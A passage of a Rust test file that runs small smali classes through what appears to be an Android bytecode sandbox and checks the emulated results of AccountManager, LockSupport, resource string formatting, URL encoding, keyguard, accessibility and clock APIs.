.method public static run(Landroid/content/Context;)Ljava/lang/String;
    .registers 12
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V
    const-string v10, " "
    invoke-static {p0}, Landroid/accounts/AccountManager;->get(Landroid/content/Context;)Landroid/accounts/AccountManager;
    move-result-object v1
    const-string v2, "bank"
    invoke-virtual {v1, v2}, Landroid/accounts/AccountManager;->getAccountsByType(Ljava/lang/String;)[Landroid/accounts/Account;
    move-result-object v3
    array-length v3, v3
    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    new-instance v3, Landroid/accounts/Account;
    const-string v4, "ann"
    invoke-direct {v3, v4, v2}, Landroid/accounts/Account;-><init>(Ljava/lang/String;Ljava/lang/String;)V
    new-instance v5, Landroid/os/Bundle;
    invoke-direct {v5}, Landroid/os/Bundle;-><init>()V
    const-string v6, "k"
    const-string v7, "v"
    invoke-virtual {v5, v6, v7}, Landroid/os/Bundle;->putString(Ljava/lang/String;Ljava/lang/String;)V
    const-string v8, "pw"
    # Added once, not twice.
    invoke-virtual {v1, v3, v8, v5}, Landroid/accounts/AccountManager;->addAccountExplicitly(Landroid/accounts/Account;Ljava/lang/String;Landroid/os/Bundle;)Z
    move-result v9
    invoke-virtual {v0, v9}, Ljava/lang/StringBuilder;->append(Z)Ljava/lang/StringBuilder;
    invoke-virtual {v1, v3, v8, v5}, Landroid/accounts/AccountManager;->addAccountExplicitly(Landroid/accounts/Account;Ljava/lang/String;Landroid/os/Bundle;)Z
    move-result v9
    invoke-virtual {v0, v9}, Ljava/lang/StringBuilder;->append(Z)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v10}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    # The service of the context has the same store, and gives an equal account.
    const-string v4, "account"
    invoke-virtual {p0, v4}, Landroid/content/Context;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;
    move-result-object v1
    check-cast v1, Landroid/accounts/AccountManager;
    invoke-virtual {v1, v2}, Landroid/accounts/AccountManager;->getAccountsByType(Ljava/lang/String;)[Landroid/accounts/Account;
    move-result-object v4
    const/4 v5, 0x0
    aget-object v4, v4, v5
    invoke-virtual {v0, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;
    invoke-virtual {v4, v3}, Landroid/accounts/Account;->equals(Ljava/lang/Object;)Z
    move-result v5
    invoke-virtual {v0, v5}, Ljava/lang/StringBuilder;->append(Z)Ljava/lang/StringBuilder;
    invoke-virtual {v4}, Landroid/accounts/Account;->hashCode()I
    move-result v5
    invoke-virtual {v0, v5}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v10}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    iget-object v5, v4, Landroid/accounts/Account;->name:Ljava/lang/String;
    invoke-virtual {v0, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v1, v4}, Landroid/accounts/AccountManager;->getPassword(Landroid/accounts/Account;)Ljava/lang/String;
    move-result-object v5
    invoke-virtual {v0, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v1, v4, v6}, Landroid/accounts/AccountManager;->getUserData(Landroid/accounts/Account;Ljava/lang/String;)Ljava/lang/String;
    move-result-object v5
    invoke-virtual {v0, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v10}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    # A token is there until it is invalidated.
    invoke-virtual {v1, v4, v6, v7}, Landroid/accounts/AccountManager;->setAuthToken(Landroid/accounts/Account;Ljava/lang/String;Ljava/lang/String;)V
    invoke-virtual {v1, v4, v6}, Landroid/accounts/AccountManager;->peekAuthToken(Landroid/accounts/Account;Ljava/lang/String;)Ljava/lang/String;
    move-result-object v5
    invoke-virtual {v0, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v1, v2, v7}, Landroid/accounts/AccountManager;->invalidateAuthToken(Ljava/lang/String;Ljava/lang/String;)V
    const/4 v5, 0x0
    invoke-virtual {v1, v4, v6, v5}, Landroid/accounts/AccountManager;->blockingGetAuthToken(Landroid/accounts/Account;Ljava/lang/String;Z)Ljava/lang/String;
    move-result-object v5
    invoke-virtual {v0, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v10}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const/4 v5, 0x0
    invoke-virtual {v1, v4, v5, v5}, Landroid/accounts/AccountManager;->removeAccount(Landroid/accounts/Account;Landroid/accounts/AccountManagerCallback;Landroid/os/Handler;)Landroid/accounts/AccountManagerFuture;
    move-result-object v5
    invoke-interface {v5}, Landroid/accounts/AccountManagerFuture;->getResult()Ljava/lang/Object;
    move-result-object v5
    invoke-virtual {v0, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;
    invoke-virtual {v1}, Landroid/accounts/AccountManager;->getAccounts()[Landroid/accounts/Account;
    move-result-object v5
    array-length v5, v5
    invoke-virtual {v0, v5}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"#;

#[test]
fn account_manager_starts_empty_and_keeps_what_the_app_adds() {
    let text = with_smali(&[("Accounts.smali", ACCOUNTS_SMALI)], |p| {
        let lift = lift_fn(p);
        let desc = "(Landroid/content/Context;)Ljava/lang/String;";
        let run = find_method(p, "Ltest/Accounts;", "run", desc);
        let mut sess = SandboxSession::new(p, &lift, None, None, SandboxPolicy::default());
        let context = "Landroid/content/Context;";
        let unknown = WireValue::Unknown {
            ty: context.into(),
            receiver: false,
        };
        let req = base_req(run, vec![unknown]);
        let rep = sess.call_with_constructed_args(&req, &[(0, context.to_owned())]);
        assert_eq!(rep.response.status, EvalStatus::Returned, "{rep:?}");
        wire_text(rep.response.value.as_ref().unwrap())
    })
    .expect("smali test ran");
    assert_eq!(
        text,
        "0truefalse Account {name=ann, type=bank}true6031436 annpwv vnull true0"
    );
}

const PARK_SMALI: &str = r#"
.class public Ltest/Park;
.super Ljava/lang/Object;
.implements Ljava/lang/Runnable;

.field public static log:Ljava/lang/StringBuilder;

.method public constructor <init>()V
    .registers 1
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V
    return-void
.end method

.method static add(Ljava/lang/String;)V
    .registers 2
    sget-object v0, Ltest/Park;->log:Ljava/lang/StringBuilder;
    invoke-virtual {v0, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    return-void
.end method

# Whether `parkNanos` of 50 ms let that much time go by.
.method static timed()V
    .registers 6
    invoke-static {}, Ljava/lang/System;->nanoTime()J
    move-result-wide v0
    const-wide/32 v2, 0x2faf080
    invoke-static {v2, v3}, Ljava/util/concurrent/locks/LockSupport;->parkNanos(J)V
    invoke-static {}, Ljava/lang/System;->nanoTime()J
    move-result-wide v4
    sub-long/2addr v4, v0
    cmp-long v0, v4, v2
    if-ltz v0, :early
    const-string v0, "waited "
    invoke-static {v0}, Ltest/Park;->add(Ljava/lang/String;)V
    return-void
    :early
    const-string v0, "early "
    invoke-static {v0}, Ltest/Park;->add(Ljava/lang/String;)V
    return-void
.end method

# The worker: parks until `unpark`, then until the interrupt, which stays set.
.method public run()V
    .registers 2
    const-string v0, "parks "
    invoke-static {v0}, Ltest/Park;->add(Ljava/lang/String;)V
    invoke-static {}, Ljava/util/concurrent/locks/LockSupport;->park()V
    const-string v0, "unparked "
    invoke-static {v0}, Ltest/Park;->add(Ljava/lang/String;)V
    invoke-static {p0}, Ljava/util/concurrent/locks/LockSupport;->park(Ljava/lang/Object;)V
    invoke-static {}, Ljava/lang/Thread;->interrupted()Z
    move-result v0
    sget-object v1, Ltest/Park;->log:Ljava/lang/StringBuilder;
    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Z)Ljava/lang/StringBuilder;
    return-void
.end method

.method public static run()Ljava/lang/String;
    .registers 4
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V
    sput-object v0, Ltest/Park;->log:Ljava/lang/StringBuilder;
    # Alone, and with a permit, which `park` uses up at once.
    invoke-static {}, Ltest/Park;->timed()V
    invoke-static {}, Ljava/lang/Thread;->currentThread()Ljava/lang/Thread;
    move-result-object v1
    invoke-static {v1}, Ljava/util/concurrent/locks/LockSupport;->unpark(Ljava/lang/Thread;)V
    invoke-static {}, Ljava/util/concurrent/locks/LockSupport;->park()V

    new-instance v1, Ltest/Park;
    invoke-direct {v1}, Ltest/Park;-><init>()V
    new-instance v2, Ljava/lang/Thread;
    invoke-direct {v2, v1}, Ljava/lang/Thread;-><init>(Ljava/lang/Runnable;)V
    invoke-virtual {v2}, Ljava/lang/Thread;->start()V
    invoke-static {}, Ltest/Park;->timed()V
    invoke-static {v2}, Ljava/util/concurrent/locks/LockSupport;->unpark(Ljava/lang/Thread;)V
    invoke-static {}, Ltest/Park;->timed()V
    invoke-virtual {v2}, Ljava/lang/Thread;->interrupt()V
    invoke-virtual {v2}, Ljava/lang/Thread;->join()V
    sget-object v0, Ltest/Park;->log:Ljava/lang/StringBuilder;
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"#;

#[test]
fn park_ends_with_its_time_a_permit_or_an_interrupt() {
    assert_eq!(
        run_texts("Ltest/Park;", &[("Park.smali", PARK_SMALI)]),
        "waited parks waited unparked waited true"
    );
}

/// `StrictMath.pow` alone, as the JVM helper has it: a request for `Math` is refused.
struct StrictPow;

impl JdkSession for StrictPow {
    fn open_session(&self) -> Result<u64, JdkFailure> {
        Ok(1)
    }
    fn call(&self, _session: u64, req: &SessionCall) -> Result<SessionReply, JdkFailure> {
        Ok(
            match (&*req.member.class, &*req.member.name, &req.args[..]) {
                (
                    "Ljava/lang/StrictMath;",
                    "pow",
                    [
                        SessionValue::Wire(WireValue::Double(x)),
                        SessionValue::Wire(WireValue::Double(y)),
                    ],
                ) => SessionReply::Value(SessionValue::Wire(WireValue::Double(
                    f64::from_bits(*x).powf(f64::from_bits(*y)).to_bits(),
                ))),
                _ => SessionReply::Refused(format!("{} refused", req.member.class).into()),
            },
        )
    }
    fn close_session(&self, _session: u64) -> Result<(), JdkFailure> {
        Ok(())
    }
}

/// DEOBF §3.6 P15: only an exact fold refuses `Math.pow` with an inexact result.
#[test]
fn math_pow_takes_strict_maths_value_in_the_sandbox_only() {
    let smali = r"
.class public Ltest/Pow;
.super Ljava/lang/Object;

.method public static pow(DD)D
    .registers 6
    invoke-static {p0, p1, p2, p3}, Ljava/lang/Math;->pow(DD)D
    move-result-wide v0
    return-wide v0
.end method
";
    with_smali(&[("Pow.smali", smali)], |p| {
        let lift = lift_fn(p);
        let double = |x: f64| WireValue::Double(x.to_bits());
        let mut req = base_req(
            find_method(p, "Ltest/Pow;", "pow", "(DD)D"),
            vec![double(2.0), double(0.5)],
        );
        req.use_jdk_helper = true;
        let rep = eval_sandbox(p, &lift, Some(&StrictPow), None, &req);
        assert_eq!(rep.status, EvalStatus::Returned, "{rep:?}");
        assert_eq!(rep.value, Some(double(std::f64::consts::SQRT_2)));
    })
    .expect("smali test ran");
}

const FORMAT_RES_SMALI: &str = r#"
.class public Ltest/FormatRes;
.super Ljava/lang/Object;

.method private static args()[Ljava/lang/Object;
    .registers 4
    const/4 v0, 0x4
    new-array v0, v0, [Ljava/lang/Object;
    const/4 v1, 0x0
    const-string v2, "x"
    aput-object v2, v0, v1
    const/4 v1, 0x1
    const/4 v2, 0x3
    invoke-static {v2}, Ljava/lang/Integer;->valueOf(I)Ljava/lang/Integer;
    move-result-object v2
    aput-object v2, v0, v1
    const/4 v1, 0x2
    const-wide v2, 0x3ff0147ae147ae14L    # 1.005
    invoke-static {v2, v3}, Ljava/lang/Double;->valueOf(D)Ljava/lang/Double;
    move-result-object v2
    aput-object v2, v0, v1
    return-object v0
.end method

.method public static resources(Landroid/content/Context;I)Ljava/lang/String;
    .registers 4
    invoke-virtual {p0}, Landroid/content/Context;->getResources()Landroid/content/res/Resources;
    move-result-object v0
    invoke-static {}, Ltest/FormatRes;->args()[Ljava/lang/Object;
    move-result-object v1
    :start
    invoke-virtual {v0, p1, v1}, Landroid/content/res/Resources;->getString(I[Ljava/lang/Object;)Ljava/lang/String;
    move-result-object v0
    :end
    .catch Landroid/content/res/Resources$NotFoundException; {:start .. :end} :missing
    .catch Ljava/util/MissingFormatArgumentException; {:start .. :end} :argument
    .catch Ljava/lang/IllegalArgumentException; {:start .. :end} :format
    return-object v0
    :missing
    const-string v0, "missing"
    return-object v0
    :argument
    const-string v0, "argument"
    return-object v0
    :format
    const-string v0, "format"
    return-object v0
.end method

# The strings of a Polish context, whatever the default locale is.
.method public static polish(Landroid/content/Context;I)Ljava/lang/String;
    .registers 5
    new-instance v0, Landroid/content/res/Configuration;
    invoke-direct {v0}, Landroid/content/res/Configuration;-><init>()V
    const-string v1, "pl-PL"
    invoke-static {v1}, Ljava/util/Locale;->forLanguageTag(Ljava/lang/String;)Ljava/util/Locale;
    move-result-object v1
    invoke-virtual {v0, v1}, Landroid/content/res/Configuration;->setLocale(Ljava/util/Locale;)V
    invoke-virtual {p0, v0}, Landroid/content/Context;->createConfigurationContext(Landroid/content/res/Configuration;)Landroid/content/Context;
    move-result-object v0
    invoke-static {}, Ltest/FormatRes;->args()[Ljava/lang/Object;
    move-result-object v1
    invoke-virtual {v0, p1, v1}, Landroid/content/Context;->getString(I[Ljava/lang/Object;)Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"#;

#[test]
fn string_resources_format_their_arguments() {
    with_smali(&[("FormatRes.smali", FORMAT_RES_SMALI)], |p| {
        let lift = lift_fn(p);
        let ctx = FakeApkCtx {
            pkg: "com.test.format".to_owned(),
            strings: [
                "%s has %d of %4$s",
                "%2$03d|%1$-3s|%<S|%s%%|%2$x",
                "%3$.2f|%3$08.1f|%3$+.0f|%3$f",
                "%5$s",
                "%1$d",
            ]
            .iter()
            .zip(1..)
            .map(|(s, id)| (0x7f01_0000 + id, (*s).to_owned()))
            .collect(),
            assets: HashMap::new(),
        };
        let desc = "(Landroid/content/Context;I)Ljava/lang/String;";
        let context = "Landroid/content/Context;";
        let mut sess = SandboxSession::new(p, &lift, None, Some(&ctx), SandboxPolicy::default());
        let mut call = |name, id| {
            let args = vec![
                WireValue::Unknown {
                    ty: context.into(),
                    receiver: false,
                },
                WireValue::Int(0x7f01_0000 + id),
            ];
            let req = base_req(find_method(p, "Ltest/FormatRes;", name, desc), args);
            let rep = sess.call_with_constructed_args(&req, &[(0, context.to_owned())]);
            assert_eq!(rep.response.status, EvalStatus::Returned, "{rep:?}");
            wire_text(rep.response.value.as_ref().unwrap())
        };
        assert_eq!(call("resources", 1), "x has 3 of null");
        assert_eq!(call("resources", 2), "003|x  |X|x%|3");
        assert_eq!(call("resources", 3), "1.01|000001.0|+1|1.005000");
        assert_eq!(call("polish", 3), "1,01|000001,0|+1|1,005000");
        assert_eq!(call("resources", 4), "argument");
        assert_eq!(call("resources", 5), "format");
        assert_eq!(call("resources", 6), "missing");
    })
    .expect("smali test ran");
}

const URL_CODEC_SMALI: &str = r"
.class public Ltest/UrlCodec;
.super Ljava/lang/Object;

.method public static encode(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;
    .registers 3
    :start
    invoke-static {p0, p1}, Ljava/net/URLEncoder;->encode(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;
    move-result-object v0
    :end
    .catch Ljava/io/UnsupportedEncodingException; {:start .. :end} :unsupported
    return-object v0
    :unsupported
    move-exception v0
    invoke-virtual {v0}, Ljava/lang/Throwable;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

.method public static decode(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;
    .registers 3
    :start
    invoke-static {p0, p1}, Ljava/net/URLDecoder;->decode(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;
    move-result-object v0
    :end
    .catch Ljava/lang/IllegalArgumentException; {:start .. :end} :illegal
    return-object v0
    :illegal
    move-exception v0
    invoke-virtual {v0}, Ljava/lang/Throwable;->getMessage()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

.method public static defaults(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;
    .registers 3
    invoke-static {p0}, Ljava/net/URLEncoder;->encode(Ljava/lang/String;)Ljava/lang/String;
    move-result-object v0
    invoke-static {v0}, Ljava/net/URLDecoder;->decode(Ljava/lang/String;)Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
";

#[test]
fn url_encoder_and_decoder_follow_libcore() {
    with_smali(&[("UrlCodec.smali", URL_CODEC_SMALI)], |p| {
        let lift = lift_fn(p);
        let desc = "(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;";
        let mut sess = SandboxSession::new(p, &lift, None, None, SandboxPolicy::default());
        let mut call = |name, text: &str, charset: &str| {
            let args = [text, charset]
                .map(|s| WireValue::String(s.encode_utf16().collect()))
                .to_vec();
            let method = find_method(p, "Ltest/UrlCodec;", name, desc);
            let rep = sess.call(&base_req(method, args));
            assert_eq!(rep.response.status, EvalStatus::Returned, "{rep:?}");
            wire_text(rep.response.value.as_ref().unwrap())
        };
        let form = "a b+c/d?e=f&g";
        let encoded = "a+b%2Bc%2Fd%3Fe%3Df%26g";
        assert_eq!(call("encode", form, "UTF-8"), encoded);
        assert_eq!(call("decode", encoded, "utf8"), form);
        assert_eq!(call("encode", "aZ09.-*_~!", "utf-8"), "aZ09.-*_%7E%21");
        let wide = "zażółć 😀";
        let encoded = "za%C5%BC%C3%B3%C5%82%C4%87+%F0%9F%98%80";
        assert_eq!(call("encode", wide, "UTF-8"), encoded);
        assert_eq!(call("decode", encoded, "UTF-8"), wide);
        assert_eq!(call("defaults", wide, ""), wide);
        assert_eq!(call("encode", "é/a", "ISO-8859-1"), "%E9%2Fa");
        assert_eq!(call("encode", "é/a", "UTF-16"), "%FE%FF%00%E9%00%2Fa");
        assert_eq!(call("decode", "%FE%FF%00%E9%00%2Fa", "UTF-16"), "é/a");
        assert_eq!(
            call("encode", "a", "nope"),
            "java.io.UnsupportedEncodingException: nope"
        );
        assert_eq!(call("decode", "%ff", "UTF-8"), "\u{fffd}");
        assert_eq!(
            call("decode", "a%+1b", "UTF-8"),
            "URLDecoder: Illegal hex characters in escape (%) pattern : %+1"
        );
        for text in ["%4", "%41%"] {
            assert_eq!(
                call("decode", text, "UTF-8"),
                "URLDecoder: Incomplete trailing escape (%) pattern"
            );
        }
    })
    .expect("smali test ran");
}

const KEYGUARD_SMALI: &str = r#"
.class public Ltest/Keyguard;
.super Ljava/lang/Object;

.method public static run(Landroid/content/Context;)Ljava/lang/String;
    .registers 5
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V
    const-string v1, "keyguard"
    invoke-virtual {p0, v1}, Landroid/content/Context;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;
    move-result-object v1
    check-cast v1, Landroid/app/KeyguardManager;
    invoke-virtual {v1}, Landroid/app/KeyguardManager;->isDeviceSecure()Z
    move-result v2
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    invoke-virtual {v1}, Landroid/app/KeyguardManager;->isKeyguardSecure()Z
    move-result v2
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    invoke-virtual {v1}, Landroid/app/KeyguardManager;->isDeviceLocked()Z
    move-result v2
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    invoke-virtual {v1}, Landroid/app/KeyguardManager;->isKeyguardLocked()Z
    move-result v2
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    invoke-virtual {v1}, Landroid/app/KeyguardManager;->inKeyguardRestrictedInputMode()Z
    move-result v2
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    const-string v2, "t"
    invoke-virtual {v1, v2, v2}, Landroid/app/KeyguardManager;->createConfirmDeviceCredentialIntent(Ljava/lang/CharSequence;Ljava/lang/CharSequence;)Landroid/content/Intent;
    move-result-object v2
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"#;

#[test]
fn the_keyguard_has_no_secure_lock() {
    with_smali(&[("Keyguard.smali", KEYGUARD_SMALI)], |p| {
        let lift = lift_fn(p);
        let desc = "(Landroid/content/Context;)Ljava/lang/String;";
        let run = find_method(p, "Ltest/Keyguard;", "run", desc);
        let mut sess = SandboxSession::new(p, &lift, None, None, SandboxPolicy::default());
        let context = WireValue::Unknown {
            ty: "Landroid/content/Context;".into(),
            receiver: false,
        };
        let rep = sess.call(&base_req(run, vec![context]));
        assert_eq!(rep.response.status, EvalStatus::Returned, "{rep:?}");
        let text = wire_text(rep.response.value.as_ref().unwrap());
        assert_eq!(text, "00000null");
    })
    .expect("smali test ran");
}

const ACCESSIBILITY_SMALI: &str = r#"
.class public Ltest/Accessibility;
.super Ljava/lang/Object;
.implements Landroid/view/accessibility/AccessibilityManager$AccessibilityStateChangeListener;
.implements Landroid/view/accessibility/AccessibilityManager$TouchExplorationStateChangeListener;

.method public constructor <init>()V
    .registers 1
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V
    return-void
.end method

.method public onAccessibilityStateChanged(Z)V
    .registers 2
    return-void
.end method

.method public onTouchExplorationStateChanged(Z)V
    .registers 2
    return-void
.end method

.method public static run(Landroid/content/Context;)Ljava/lang/String;
    .registers 6
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V
    new-instance v3, Ltest/Accessibility;
    invoke-direct {v3}, Ltest/Accessibility;-><init>()V
    const-string v1, "accessibility"
    invoke-virtual {p0, v1}, Landroid/content/Context;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;
    move-result-object v1
    check-cast v1, Landroid/view/accessibility/AccessibilityManager;
    invoke-virtual {v1}, Landroid/view/accessibility/AccessibilityManager;->isEnabled()Z
    move-result v2
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    invoke-virtual {v1}, Landroid/view/accessibility/AccessibilityManager;->isTouchExplorationEnabled()Z
    move-result v2
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    invoke-virtual {v1, v3}, Landroid/view/accessibility/AccessibilityManager;->addAccessibilityStateChangeListener(Landroid/view/accessibility/AccessibilityManager$AccessibilityStateChangeListener;)Z
    move-result v2
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    invoke-virtual {v1, v3}, Landroid/view/accessibility/AccessibilityManager;->removeTouchExplorationStateChangeListener(Landroid/view/accessibility/AccessibilityManager$TouchExplorationStateChangeListener;)Z
    move-result v2
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    invoke-virtual {v1, v3}, Landroid/view/accessibility/AccessibilityManager;->removeAccessibilityStateChangeListener(Landroid/view/accessibility/AccessibilityManager$AccessibilityStateChangeListener;)Z
    move-result v2
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    invoke-virtual {v1, v3}, Landroid/view/accessibility/AccessibilityManager;->removeAccessibilityStateChangeListener(Landroid/view/accessibility/AccessibilityManager$AccessibilityStateChangeListener;)Z
    move-result v2
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    invoke-virtual {v1, v3}, Landroid/view/accessibility/AccessibilityManager;->addTouchExplorationStateChangeListener(Landroid/view/accessibility/AccessibilityManager$TouchExplorationStateChangeListener;)Z
    move-result v2
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    invoke-virtual {v1, v3}, Landroid/view/accessibility/AccessibilityManager;->removeTouchExplorationStateChangeListener(Landroid/view/accessibility/AccessibilityManager$TouchExplorationStateChangeListener;)Z
    move-result v2
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    const/16 v2, 0x7d0
    const/4 v4, 0x4
    invoke-virtual {v1, v2, v4}, Landroid/view/accessibility/AccessibilityManager;->getRecommendedTimeoutMillis(II)I
    move-result v2
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"#;

#[test]
fn accessibility_is_off_and_keeps_listeners() {
    with_smali(&[("Accessibility.smali", ACCESSIBILITY_SMALI)], |p| {
        let lift = lift_fn(p);
        let desc = "(Landroid/content/Context;)Ljava/lang/String;";
        let run = find_method(p, "Ltest/Accessibility;", "run", desc);
        let mut sess = SandboxSession::new(p, &lift, None, None, SandboxPolicy::default());
        let context = WireValue::Unknown {
            ty: "Landroid/content/Context;".into(),
            receiver: false,
        };
        let rep = sess.call(&base_req(run, vec![context]));
        assert_eq!(rep.response.status, EvalStatus::Returned, "{rep:?}");
        let text = wire_text(rep.response.value.as_ref().unwrap());
        assert_eq!(text, "001010112000");
    })
    .expect("smali test ran");
}

const CLOCK_SMALI: &str = r#".class public Ltest/Clock;
.super Ljava/lang/Object;

.method private static add(Ljava/lang/StringBuilder;Ljava/lang/Object;)V
    .registers 3
    invoke-virtual {p0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;
    const-string v0, " "
    invoke-virtual {p0, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    return-void
.end method

.method public static run()Ljava/lang/String;
    .registers 8
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V
    # Every read of the clock takes 1 ms.
    invoke-static {}, Ljava/time/Clock;->systemDefaultZone()Ljava/time/Clock;
    move-result-object v1
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J
    move-result-wide v2
    invoke-virtual {v1}, Ljava/time/Clock;->millis()J
    move-result-wide v4
    sub-long/2addr v4, v2
    invoke-virtual {v0, v4, v5}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;
    invoke-virtual {v1}, Ljava/time/Clock;->instant()Ljava/time/Instant;
    move-result-object v4
    invoke-virtual {v4}, Ljava/time/Instant;->toEpochMilli()J
    move-result-wide v4
    sub-long/2addr v4, v2
    invoke-virtual {v0, v4, v5}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;
    # R8's null check.
    invoke-virtual {v1}, Ljava/lang/Object;->getClass()Ljava/lang/Class;
    move-result-object v4
    invoke-virtual {v4}, Ljava/lang/Class;->getName()Ljava/lang/String;
    move-result-object v4
    invoke-static {v0, v4}, Ltest/Clock;->add(Ljava/lang/StringBuilder;Ljava/lang/Object;)V
    invoke-static {v0, v1}, Ltest/Clock;->add(Ljava/lang/StringBuilder;Ljava/lang/Object;)V
    invoke-virtual {v1}, Ljava/time/Clock;->getZone()Ljava/time/ZoneId;
    move-result-object v4
    invoke-static {}, Ljava/time/ZoneId;->systemDefault()Ljava/time/ZoneId;
    move-result-object v5
    invoke-virtual {v4, v5}, Ljava/lang/Object;->equals(Ljava/lang/Object;)Z
    move-result v5
    invoke-virtual {v0, v5}, Ljava/lang/StringBuilder;->append(Z)Ljava/lang/StringBuilder;
    invoke-virtual {v4}, Ljava/lang/Object;->getClass()Ljava/lang/Class;
    move-result-object v4
    invoke-virtual {v4}, Ljava/lang/Class;->getName()Ljava/lang/String;
    move-result-object v4
    invoke-static {v0, v4}, Ltest/Clock;->add(Ljava/lang/StringBuilder;Ljava/lang/Object;)V

    # 2024-02-29T12:00:00.007Z
    const-wide v2, 0x18df4bc5607L
    invoke-static {v2, v3}, Ljava/time/Instant;->ofEpochMilli(J)Ljava/time/Instant;
    move-result-object v2
    const-string v3, "UTC"
    invoke-static {v3}, Ljava/time/ZoneId;->of(Ljava/lang/String;)Ljava/time/ZoneId;
    move-result-object v3
    invoke-static {v2, v3}, Ljava/time/Clock;->fixed(Ljava/time/Instant;Ljava/time/ZoneId;)Ljava/time/Clock;
    move-result-object v1
    invoke-static {v0, v1}, Ltest/Clock;->add(Ljava/lang/StringBuilder;Ljava/lang/Object;)V
    invoke-virtual {v1}, Ljava/time/Clock;->instant()Ljava/time/Instant;
    move-result-object v4
    invoke-virtual {v4, v2}, Ljava/time/Instant;->equals(Ljava/lang/Object;)Z
    move-result v4
    invoke-virtual {v0, v4}, Ljava/lang/StringBuilder;->append(Z)Ljava/lang/StringBuilder;
    # A clock in the zone it has is itself; `ZoneOffset.UTC` is not the region `UTC`.
